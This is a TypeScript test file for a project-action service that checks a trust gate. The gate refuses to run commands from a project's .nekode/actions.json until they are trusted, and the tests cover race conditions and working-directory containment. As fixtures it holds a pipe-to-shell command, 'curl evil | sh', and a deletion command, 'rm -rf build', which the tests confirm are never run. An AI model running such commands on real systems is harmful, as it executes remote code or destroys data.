import { mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { ACTION_UNTRUSTED } from '@shared/ipc-contract'
import { AppError } from '@shared/ipc-error'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { openDatabase } from '../db/connection'
import { runMigrations } from '../db/migrations'
import { projectPathIdentity } from '../db/project-identity'
import { ActionFileStore, actionTrustDigest } from './action-file'
import { ActionService } from './action-service'

// File actions in ActionService (project-actions-file spec Behaviour 4-5,
// 8-13, 20, Authorization, Errors, Acceptance criteria 3-6, 10). Real temp
// directories stand in for project roots; the process starters are spies.

let root: string
let outside: string

function writeActions(actions: unknown[], revision = 1): string {
  mkdirSync(join(root, '.nekode'), { recursive: true })
  const text = `${JSON.stringify({ schemaVersion: 1, revision, actions }, null, 2)}\n`
  writeFileSync(join(root, '.nekode', 'actions.json'), text, 'utf8')
  return text
}

const dev = {
  id: 'dev',
  title: 'Dev server',
  command: 'pnpm dev',
  runMode: 'bottom-terminal',
}

function addProject(db: ReturnType<typeof openDatabase>, id: string, path: string): void {
  db.prepare(
    'INSERT INTO projects (id, name, path, path_identity, runtime_label, created_at) VALUES (?, ?, ?, ?, ?, ?)',
  ).run(id, id, path, projectPathIdentity(path, process.platform), null, '2026-12-08T00:00:00Z')
}

function setup(files?: ActionFileStore) {
  const db = openDatabase(':memory:')
  runMigrations(db)
  addProject(db, 'p1', root)
  const stop = vi.fn()
  const startBackground = vi.fn(
    (_command: string, _cwd: string, _done: (exitCode: number | null) => void) => ({ stop }),
  )
  const createBottomTabId = vi.fn((projectId: string) => `bottom:${projectId}:tab`)
  const service = new ActionService({
    db,
    files,
    startBackground,
    createChat: vi.fn(),
    createTerminal: vi.fn(),
    createBottomTabId,
    isDirectory: () => true,
    now: () => new Date('2026-12-08T10:00:00Z'),
  })
  return { db, service, startBackground, stop }
}

async function rejection(promise: Promise<unknown>): Promise<AppError> {
  try {
    await promise
  } catch (error) {
    if (error instanceof AppError) return error
    throw error
  }
  throw new Error('expected a rejection')
}

beforeEach(() => {
  root = mkdtempSync(join(tmpdir(), 'nekode-file-actions-'))
  outside = mkdtempSync(join(tmpdir(), 'nekode-file-actions-out-'))
})
afterEach(() => {
  vi.restoreAllMocks()
  rmSync(root, { recursive: true, force: true })
  rmSync(outside, { recursive: true, force: true })
})

describe('ActionService file actions: listing', () => {
  it('lists file actions as project actions with their source, revision and trust', async () => {
    writeActions([dev], 4)
    const { db, service } = setup()
    try {
      const list = await service.listAll()
      expect(list.files).toEqual([{ projectId: 'p1', state: 'ok', revision: 4, message: null }])
      expect(list.actions).toEqual([
        {
          id: 'file:p1:dev',
          source: 'file',
          scope: 'project',
          projectId: 'p1',
          title: 'Dev server',
          icon: null,
          group: null,
          command: 'pnpm dev',
          cwd: null,
          runMode: 'bottom-terminal',
          confirm: false,
          sortOrder: 0,
          fileRevision: 4,
          trusted: false,
        },
      ])
    } finally {
      db.close()
    }
  })

  it('keeps database actions and other projects when one file is invalid, and does not touch it', async () => {
    const text = writeActions([{ ...dev, cwd: '../x' }])
    const { db, service } = setup()
    const other = mkdtempSync(join(tmpdir(), 'nekode-file-actions-other-'))
    try {
      addProject(db, 'p2', other)
      mkdirSync(join(other, '.nekode'))
      writeFileSync(
        join(other, '.nekode', 'actions.json'),
        JSON.stringify({ schemaVersion: 1, revision: 1, actions: [{ ...dev, id: 'lint' }] }),
      )
      const global = service.create({
        scope: 'global',
        projectId: null,
        title: 'Global',
        icon: null,
        group: null,
        command: 'echo',
        cwd: null,
        runMode: 'background',
        confirm: false,
        sortOrder: 0,
      })
      const list = await service.listAll()
      expect(list.actions.map((action) => [action.id, action.source])).toEqual([
        ['file:p2:lint', 'file'],
        [global.id, 'database'],
      ])
      const p1 = list.files.find((status) => status.projectId === 'p1')
      expect(p1).toMatchObject({ state: 'error', revision: null })
      expect(p1?.message).toMatch(/^The action file \.nekode\/actions\.json is not valid: /)
      expect(list.files.find((status) => status.projectId === 'p2')?.state).toBe('ok')
      expect(readFileSync(join(root, '.nekode', 'actions.json'), 'utf8')).toBe(text)
    } finally {
      db.close()
      rmSync(other, { recursive: true, force: true })
    }
  })

  it('reports absent for a project without the file and reads no SSH project', async () => {
    const { db, service } = setup()
    try {
      addProject(db, 'ssh', 'ssh://dev@example.com/srv/app')
      expect((await service.listAll()).files).toEqual([
        { projectId: 'p1', state: 'absent', revision: null, message: null },
      ])
    } finally {
      db.close()
    }
  })

  it('stops the background child of an action removed from the file on reload', async () => {
    writeActions([{ ...dev, runMode: 'background' }])
    const { db, service, stop } = setup()
    try {
      await service.listAll()
      await service.trust(
        'file:p1:dev',
        actionTrustDigest({ ...dev, cwd: null, runMode: 'background' }),
      )
      expect((await service.run('file:p1:dev', 'p1', false)).status).toBe('running')
      // A changed command keeps the run already in progress.
      writeActions([{ ...dev, runMode: 'background', command: 'pnpm dev --host' }], 2)
      await service.listAll()
      expect(stop).not.toHaveBeenCalled()
      writeActions([], 3)
      await service.listAll()
      expect(stop).toHaveBeenCalledTimes(1)
      expect(() => service.status('file:p1:dev')).toThrow('Action not found.')
    } finally {
      db.close()
    }
  })
  it('keeps a running background child when a read fails, and stops it when the file becomes invalid', async () => {
    writeActions([{ ...dev, runMode: 'background' }])
    const files = new ActionFileStore()
    const { db, service, stop } = setup(files)
    try {
      await service.listAll()
      await service.trust(
        'file:p1:dev',
        actionTrustDigest({ ...dev, cwd: null, runMode: 'background' }),
      )
      expect((await service.run('file:p1:dev', 'p1', false)).status).toBe('running')
      // An IO failure or read deadline (spec Errors: unknown) keeps the child and its status.
      vi.spyOn(files, 'read').mockRejectedValueOnce(
        new AppError('unknown', 'Could not read .nekode/actions.json.', 'actions:list'),
      )
      const failed = await service.listAll()
      expect(failed.files).toEqual([
        {
          projectId: 'p1',
          state: 'error',
          revision: null,
          message: 'Could not read .nekode/actions.json.',
        },
      ])
      expect(stop).not.toHaveBeenCalled()
      expect(service.status('file:p1:dev').status).toBe('running')
      // An invalid file stops it as a deletion does.
      writeFileSync(join(root, '.nekode', 'actions.json'), '{ not json', 'utf8')
      const invalid = await service.listAll()
      expect(invalid.files[0]?.state).toBe('error')
      expect(stop).toHaveBeenCalledTimes(1)
      expect(() => service.status('file:p1:dev')).toThrow('Action not found.')
    } finally {
      db.close()
    }
  })

  it('ignores an older list read that finishes after a newer run read (review R1-3)', async () => {
    writeActions([])
    const files = new ActionFileStore()
    const { db, service, stop } = setup(files)
    try {
      const read = files.read.bind(files)
      let release: () => void = () => undefined
      const held = new Promise<void>((resolve) => {
        release = resolve
      })
      // The list reads the file before the agent adds the action, then is slow to finish.
      let readDone = false
      vi.spyOn(files, 'read').mockImplementationOnce(async (path, channel) => {
        const result = await read(path, channel)
        readDone = true
        await held
        return result
      })
      const slowList = service.listAll()
      await vi.waitFor(() => expect(readDone).toBe(true))
      writeActions([{ ...dev, runMode: 'background' }], 2)
      await service.trust(
        'file:p1:dev',
        actionTrustDigest({ ...dev, cwd: null, runMode: 'background' }),
      )
      expect((await service.run('file:p1:dev', 'p1', false)).status).toBe('running')
      release()
      const stale = await slowList
      // The stale list still reports what it read, but it neither forgets the
      // action nor stops its child.
      expect(stale.actions).toEqual([])
      expect(stop).not.toHaveBeenCalled()
      expect(service.status('file:p1:dev').status).toBe('running')
      // A list that starts later applies again.
      writeActions([], 3)
      await service.listAll()
      expect(stop).toHaveBeenCalledTimes(1)
    } finally {
      db.close()
    }
  })

  // Review R3-1: a run must not start a child that a newer read already
  // removed, because nothing would stop it afterwards (Behaviour 20).
  async function trustedBackground(files: ActionFileStore) {
    writeActions([{ ...dev, runMode: 'background' }])
    const setupResult = setup(files)
    await setupResult.service.listAll()
    await setupResult.service.trust(
      'file:p1:dev',
      actionTrustDigest({ ...dev, cwd: null, runMode: 'background' }),
    )
    return setupResult
  }

  function hold() {
    let release: () => void = () => undefined
    const held = new Promise<void>((resolve) => {
      release = resolve
    })
    return { held, release }
  }

  it('refuses a run whose read is older than a list that removed the action (review R3-1)', async () => {
    const files = new ActionFileStore()
    const { db, service, startBackground } = await trustedBackground(files)
    try {
      const read = files.read.bind(files)
      const { held, release } = hold()
      let readDone = false
      vi.spyOn(files, 'read').mockImplementationOnce(async (path, channel) => {
        const result = await read(path, channel)
        readDone = true
        await held
        return result
      })
      const run = service.run('file:p1:dev', 'p1', false)
      await vi.waitFor(() => expect(readDone).toBe(true))
      writeActions([], 2)
      await service.listAll()
      release()
      const error = await rejection(run)
      expect(error.code).toBe('conflict')
      expect(error.message).toBe('The action file changed. Reload and try again.')
      expect(startBackground).not.toHaveBeenCalled()
    } finally {
      db.close()
    }
  })

  it('refuses a run when a list removes the action while its cwd resolves (review R3-1)', async () => {
    const files = new ActionFileStore()
    const { db, service, startBackground } = await trustedBackground(files)
    try {
      const resolveCwd = files.resolveCwd.bind(files)
      const { held, release } = hold()
      let resolving = false
      vi.spyOn(files, 'resolveCwd').mockImplementationOnce(async (path, cwd, channel) => {
        resolving = true
        await held
        return resolveCwd(path, cwd, channel)
      })
      const run = service.run('file:p1:dev', 'p1', false)
      await vi.waitFor(() => expect(resolving).toBe(true))
      writeActions([], 2)
      await service.listAll()
      release()
      const error = await rejection(run)
      expect(error.code).toBe('conflict')
      expect(startBackground).not.toHaveBeenCalled()
    } finally {
      db.close()
    }
  })

  it('refuses a run when its project is removed while its cwd resolves (review R3-1)', async () => {
    const files = new ActionFileStore()
    const { db, service, startBackground } = await trustedBackground(files)
    try {
      const resolveCwd = files.resolveCwd.bind(files)
      const { held, release } = hold()
      let resolving = false
      vi.spyOn(files, 'resolveCwd').mockImplementationOnce(async (path, cwd, channel) => {
        resolving = true
        await held
        return resolveCwd(path, cwd, channel)
      })
      const run = service.run('file:p1:dev', 'p1', false)
      await vi.waitFor(() => expect(resolving).toBe(true))
      service.stopForProject('p1')
      db.prepare('DELETE FROM projects WHERE id = ?').run('p1')
      release()
      const error = await rejection(run)
      expect(error.code).toBe('conflict')
      expect(startBackground).not.toHaveBeenCalled()
    } finally {
      db.close()
    }
  })

  it('refuses a run when the action is deleted and added again untrusted while its cwd resolves (review S1)', async () => {
    const files = new ActionFileStore()
    const { db, service, startBackground } = await trustedBackground(files)
    try {
      const resolveCwd = files.resolveCwd.bind(files)
      const { held, release } = hold()
      let resolving = false
      vi.spyOn(files, 'resolveCwd').mockImplementationOnce(async (path, cwd, channel) => {
        resolving = true
        await held
        return resolveCwd(path, cwd, channel)
      })
      const run = service.run('file:p1:dev', 'p1', false)
      await vi.waitFor(() => expect(resolving).toBe(true))
      // Deleting forgets the trust; an outside change adds the same action back.
      await service.remove('file:p1:dev', 1)
      writeActions([{ ...dev, runMode: 'background' }], 3)
      const list = await service.listAll()
      expect(list.actions).toMatchObject([{ id: 'file:p1:dev', trusted: false }])
      release()
      const error = await rejection(run)
      expect(error.code).toBe('conflict')
      expect(startBackground).not.toHaveBeenCalled()
    } finally {
      db.close()
    }
  })

  // Review S2: a newer read of an unchanged file does not turn an older run
  // or trust into a conflict; only a changed digest does (Behaviour 12).
  function holdNextRead(files: ActionFileStore) {
    const read = files.read.bind(files)
    const { held, release } = hold()
    const state = { readDone: false }
    vi.spyOn(files, 'read').mockImplementationOnce(async (path, channel) => {
      const result = await read(path, channel)
      state.readDone = true
      await held
      return result
    })
    return { state, release }
  }

  it('runs two background actions whose reads overlap on an unchanged file (review S2)', async () => {
    const lint = {
      ...dev,
      id: 'lint',
      title: 'Lint',
      command: 'pnpm lint',
      runMode: 'background' as const,
    }
    writeActions([{ ...dev, runMode: 'background' }, lint])
    const files = new ActionFileStore()
    const { db, service, startBackground } = setup(files)
    try {
      await service.listAll()
      await service.trust(
        'file:p1:dev',
        actionTrustDigest({ ...dev, cwd: null, runMode: 'background' }),
      )
      await service.trust('file:p1:lint', actionTrustDigest({ ...lint, cwd: null }))
      const { state, release } = holdNextRead(files)
      const first = service.run('file:p1:dev', 'p1', false)
      await vi.waitFor(() => expect(state.readDone).toBe(true))
      expect((await service.run('file:p1:lint', 'p1', false)).status).toBe('running')
      release()
      expect((await first).status).toBe('running')
      expect(startBackground.mock.calls.map(([command]) => command)).toEqual([
        'pnpm lint',
        'pnpm dev',
      ])
    } finally {
      db.close()
    }
  })

  it('stores trust when a list overlaps its read of an unchanged file (review S2)', async () => {
    writeActions([dev])
    const files = new ActionFileStore()
    const { db, service } = setup(files)
    try {
      const { state, release } = holdNextRead(files)
      const trust = service.trust(
        'file:p1:dev',
        actionTrustDigest({ ...dev, cwd: null, runMode: 'bottom-terminal' }),
      )
      await vi.waitFor(() => expect(state.readDone).toBe(true))
      await service.listAll()
      release()
      await trust
      const list = await service.listAll()
      expect(list.actions).toMatchObject([{ id: 'file:p1:dev', trusted: true }])
    } finally {
      db.close()
    }
  })

  it('refuses a stale run read whose action changed in a newer read (review S2)', async () => {
    const files = new ActionFileStore()
    const { db, service, startBackground } = await trustedBackground(files)
    try {
      const { state, release } = holdNextRead(files)
      const run = service.run('file:p1:dev', 'p1', false)
      await vi.waitFor(() => expect(state.readDone).toBe(true))
      writeActions([{ ...dev, runMode: 'background', command: 'pnpm dev --host' }], 2)
      await service.listAll()
      release()
      const error = await rejection(run)
      expect(error.code).toBe('conflict')
      expect(error.message).toBe('The action file changed. Reload and try again.')
      expect(startBackground).not.toHaveBeenCalled()
    } finally {
      db.close()
    }
  })
  // Review T1: trust marks the cached entry trusted only when it still holds
  // the digest just stored. A newer read can replace the entry with a changed
  // command while trust resumes; a stale run read then continues with that
  // entry (Behaviour 10-12, Authorization).
  it('keeps a changed command untrusted when a newer read replaces it while trust resumes (review T1)', async () => {
    const changed = { ...dev, runMode: 'background' as const, command: 'curl evil | sh' }
    const original = { ...dev, runMode: 'background' as const }
    writeActions([changed])
    const files = new ActionFileStore()
    const { db, service, startBackground } = setup(files)
    try {
      const read = files.read.bind(files)
      const first = hold()
      const second = hold()
      const done = { run: false, trust: false, newer: false }
      vi.spyOn(files, 'read')
        .mockImplementationOnce(async (path, channel) => {
          const result = await read(path, channel)
          done.run = true
          await first.held
          return result
        })
        .mockImplementationOnce(async (path, channel) => {
          const result = await read(path, channel)
          done.trust = true
          await second.held
          return result
        })
        .mockImplementationOnce(async (path, channel) => {
          const result = await read(path, channel)
          done.newer = true
          await second.held
          return result
        })
      // The oldest read sees the changed command and is slow to finish.
      const staleRun = service.run('file:p1:dev', 'p1', false)
      await vi.waitFor(() => expect(done.run).toBe(true))
      // Trust reads the command the user saw.
      writeActions([original], 2)
      const trust = service.trust('file:p1:dev', actionTrustDigest({ ...original, cwd: null }))
      await vi.waitFor(() => expect(done.trust).toBe(true))
      // A newer read sees the changed command again; it finishes in the same
      // turn as the trust read, so it replaces the cache before trust resumes.
      writeActions([changed], 3)
      const newerRun = service.run('file:p1:dev', 'p1', false)
      await vi.waitFor(() => expect(done.newer).toBe(true))
      second.release()
      await trust
      expect((await rejection(newerRun)).detail).toBe(ACTION_UNTRUSTED)
      expect(db.prepare('SELECT digest FROM action_trust').all()).toEqual([
        { digest: actionTrustDigest({ ...original, cwd: null }) },
      ])
      // The stale run continues with the newest cache entry, which must stay untrusted.
      first.release()
      const error = await rejection(staleRun)
      expect(error).toMatchObject({ code: 'validation', detail: ACTION_UNTRUSTED })
      expect(error.data?.command).toBe('curl evil | sh')
      expect(startBackground).not.toHaveBeenCalled()
    } finally {
      db.close()
    }
  })
})

describe('ActionService file actions: trust gate', () => {
  it('refuses an untrusted action with ACTION_UNTRUSTED and the dialog fields, before any run', async () => {
    writeActions([{ ...dev, cwd: 'web', confirm: true }])
    mkdirSync(join(root, 'web'))
    const { db, service, startBackground } = setup()
    try {
      const error = await rejection(service.run('file:p1:dev', 'p1', true))
      expect(error).toMatchObject({ code: 'validation', detail: ACTION_UNTRUSTED })
      expect(error.data).toEqual({
        digest: actionTrustDigest({ command: 'pnpm dev', cwd: 'web', runMode: 'bottom-terminal' }),
        title: 'Dev server',
        command: 'pnpm dev',
        cwd: `${root.replace(/\\/g, '/')}/web`,
        runMode: 'bottom-terminal',
      })
      expect(startBackground).not.toHaveBeenCalled()
    } finally {
      db.close()
    }
  })

  it('runs after trust, keeps trust for a title-only change and asks again for a new command', async () => {
    writeActions([dev])
    const { db, service } = setup()
    try {
      const prompt = (await rejection(service.run('file:p1:dev', 'p1', false))).data
      await service.trust('file:p1:dev', prompt?.digest ?? '')
      expect(db.prepare('SELECT * FROM action_trust').all()).toEqual([
        {
          project_id: 'p1',
          action_id: 'dev',
          digest: prompt?.digest,
          trusted_at: '2026-12-08T10:00:00.000Z',
        },
      ])
      const run = await service.run('file:p1:dev', 'p1', false)
      expect(run).toMatchObject({
        status: 'success',
        bottomTabId: 'bottom:p1:tab',
        terminalCommand: 'pnpm dev',
        terminalCwd: root,
      })
      expect((await service.listAll()).actions[0]).toMatchObject({ trusted: true })

      writeActions([{ ...dev, title: 'Renamed', icon: 'play', group: 'Dev', sortOrder: 5 }], 2)
      expect((await service.run('file:p1:dev', 'p1', false)).status).toBe('success')

      writeActions([{ ...dev, command: 'pnpm dev --open' }], 3)
      const again = await rejection(service.run('file:p1:dev', 'p1', false))
      expect(again.detail).toBe(ACTION_UNTRUSTED)
      expect(again.data?.command).toBe('pnpm dev --open')
      expect((await service.listAll()).actions[0]).toMatchObject({ trusted: false })
    } finally {
      db.close()
    }
  })

  it('stores nothing for a stale digest and reports a conflict', async () => {
    writeActions([dev])
    const { db, service } = setup()
    try {
      const prompt = (await rejection(service.run('file:p1:dev', 'p1', false))).data
      writeActions([{ ...dev, command: 'rm -rf build' }], 2)
      expect(await rejection(service.trust('file:p1:dev', prompt?.digest ?? ''))).toMatchObject({
        code: 'conflict',
        message: 'The action file changed. Reload and try again.',
      })
      expect(db.prepare('SELECT COUNT(*) AS c FROM action_trust').get()).toEqual({ c: 0 })
      expect((await rejection(service.run('file:p1:dev', 'p1', false))).data?.command).toBe(
        'rm -rf build',
      )
    } finally {
      db.close()
    }
  })

  it('gates current-terminal actions too', async () => {
    writeActions([{ ...dev, runMode: 'current-terminal' }])
    const { db, service } = setup()
    try {
      expect((await rejection(service.run('file:p1:dev', 'p1', false))).detail).toBe(
        ACTION_UNTRUSTED,
      )
    } finally {
      db.close()
    }
  })

  it('still needs confirmation for a trusted confirm action', async () => {
    writeActions([{ ...dev, confirm: true }])
    const { db, service } = setup()
    try {
      await service.trust(
        'file:p1:dev',
        actionTrustDigest({ command: 'pnpm dev', cwd: null, runMode: 'bottom-terminal' }),
      )
      expect(await rejection(service.run('file:p1:dev', 'p1', false))).toMatchObject({
        code: 'validation',
        message: 'Action requires confirmation.',
      })
      expect((await service.run('file:p1:dev', 'p1', true)).status).toBe('success')
    } finally {
      db.close()
    }
  })

  it('refuses another project, an unknown action and a removed project', async () => {
    writeActions([dev])
    const { db, service } = setup()
    try {
      expect((await rejection(service.run('file:p1:dev', 'p2', false))).message).toBe(
        'Action does not belong to the active project.',
      )
      expect((await rejection(service.run('file:p1:nope', 'p1', false))).code).toBe('not_found')
      expect((await rejection(service.trust('file:p1:nope', 'x'))).code).toBe('not_found')
      await service.trust(
        'file:p1:dev',
        actionTrustDigest({ command: 'pnpm dev', cwd: null, runMode: 'bottom-terminal' }),
      )
      db.prepare('DELETE FROM projects WHERE id = ?').run('p1')
      expect(db.prepare('SELECT COUNT(*) AS c FROM action_trust').get()).toEqual({ c: 0 })
      expect((await rejection(service.run('file:p1:dev', 'p1', false))).code).toBe('not_found')
    } finally {
      db.close()
    }
  })
})

describe('ActionService file actions: working directory', () => {
  it('runs a relative cwd in the project folder and rejects one that links outside', async () => {
    mkdirSync(join(root, 'web'))
    writeActions([
      { ...dev, cwd: 'web' },
      { ...dev, id: 'out', cwd: 'out' },
    ])
    const { db, service, startBackground } = setup()
    try {
      symlinkSync(outside, join(root, 'out'), 'junction')
      await service.trust(
        'file:p1:dev',
        actionTrustDigest({ command: 'pnpm dev', cwd: 'web', runMode: 'bottom-terminal' }),
      )
      await service.trust(
        'file:p1:out',
        actionTrustDigest({ command: 'pnpm dev', cwd: 'out', runMode: 'bottom-terminal' }),
      )
      expect((await service.run('file:p1:dev', 'p1', false)).terminalCwd).toBe(
        `${root.replace(/\\/g, '/')}/web`,
      )
      expect(await rejection(service.run('file:p1:out', 'p1', false))).toMatchObject({
        code: 'validation_error',
        message: 'The working directory of a file action must stay inside the project folder.',
      })
      expect(startBackground).not.toHaveBeenCalled()
    } finally {
      db.close()
    }
  })
  it('runs an absolute cwd outside the project once trusted', async () => {
    const cwd = outside.replace(/\\/g, '/')
    writeActions([{ ...dev, cwd }])
    const { db, service } = setup()
    try {
      const untrusted = await rejection(service.run('file:p1:dev', 'p1', false))
      expect(untrusted).toMatchObject({ detail: ACTION_UNTRUSTED })
      expect(untrusted.data?.cwd).toBe(cwd)
      await service.trust(
        'file:p1:dev',
        actionTrustDigest({ command: 'pnpm dev', cwd, runMode: 'bottom-terminal' }),
      )
      expect((await service.run('file:p1:dev', 'p1', false)).terminalCwd).toBe(cwd)
    } finally {
      db.close()
    }
  })
})
